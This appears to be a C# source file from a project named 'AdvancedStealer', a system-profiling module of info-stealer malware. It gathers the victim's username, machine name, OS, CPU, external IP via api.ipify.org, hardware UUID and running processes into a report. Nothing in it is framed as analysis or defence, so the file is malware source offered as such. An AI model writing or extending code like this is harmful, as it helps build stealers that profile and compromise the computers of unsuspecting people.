using System;
using System.Diagnostics;
using System.Net;
using System.Management; // Adicionar referência System.Management.dll no projeto
using System.Text;

namespace AdvancedStealer.Modules
{
    public class SystemExtractor
    {
        public string GetFullReport()
        {
            StringBuilder sb = new StringBuilder();
            sb.AppendLine($"User: {Environment.UserName}");
            sb.AppendLine($"PC Name: {Environment.MachineName}");
            sb.AppendLine($"OS: {Environment.OSVersion}");
            sb.AppendLine($"CPU: {GetCpuInfo()}");
            sb.AppendLine($"IP: {GetExternalIP()}");
            sb.AppendLine($"HWID: {GetHWID()}");
            sb.AppendLine("\n--- Running Processes ---");
            
            foreach (var p in Process.GetProcesses())
            {
                sb.AppendLine(p.ProcessName);
            }

            return sb.ToString();
        }

        private string GetExternalIP()
        {
            try { return new WebClient().DownloadString("https://api.ipify.org"); }
            catch { return "Unknown"; }
        }

        private string GetCpuInfo()
        {
            try
            {
                using (var searcher = new ManagementObjectSearcher("Select Name from Win32_Processor"))
                {
                    foreach (var item in searcher.Get()) return item["Name"].ToString();
                }
            }
            catch { }
            return "Unknown";
        }

        private string GetHWID()
        {
            try
            {
                using (var searcher = new ManagementObjectSearcher("Select UUID from Win32_ComputerSystemProduct"))
                {
                    foreach (var item in searcher.Get()) return item["UUID"].ToString();
                }
            }
            catch { }
            return "Unknown";
        }
    }
}
